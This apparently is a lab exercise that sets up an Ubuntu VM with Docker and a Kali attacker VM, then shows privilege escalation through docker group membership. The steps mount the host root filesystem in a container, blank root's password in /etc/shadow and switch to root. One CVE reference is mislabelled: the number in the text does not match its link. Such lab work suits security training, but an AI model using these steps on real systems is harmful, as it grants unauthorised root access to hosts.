## CVE
~~[[CVE: 2020-7991]Adive Framework 2.0.8 - Cross-Site Request Forgery (Change Admin Password)](https://www.exploit-db.com/exploits/47966)~~

[[CVE: 2021-21184]Docker Container Privilege Escalation](https://nvd.nist.gov/vuln/detail/CVE-2021-21284)

[Linux Privilege Escalation - Docker Group](https://www.youtube.com/watch?v=pRBj2dm4CDU)

## Setup
* Obtain an Ubuntu VM ISO and set up the Ubuntu box that will host Docker with it.
* Go to https://download.docker.com/linux/ubuntu/dists/focal/pool/stable/amd64/ and download and install `containerd.io_1.3.9-1_amd64.deb`, `docker-ce-cli_20.10.2~3-0~ubuntu-focal_amd64.deb`, and `docker-ce_20.10.2~3-0~ubuntu-focal_amd64.deb`.
* Create a low privilege account without sudo access in the Docker group on the Ubuntu VM (lowpriv_elf).
* Install SSH on the Ubuntu VM.
* Setup a Kali VM on the same network as the Ubuntu VM.

## Execution
* From the Kali VM, SSH into the lowpriv account on the Ubuntu VM.
* `docker run -v /:/mnt -it alpine`
* cd to mnt and ls to see that it contains the root file system of the host system that has been volume mounted.
* `vi /etc/shadow` edit the /etc/shadow file and delete the password field of root so that there is no password set.
* Save your changes to /etc/shadow and exit the docker container to go back to lowpriv_elf@ubuntu.
* `su - root` and you should able to elevate to root from lowpriv_elf because there is no root password.
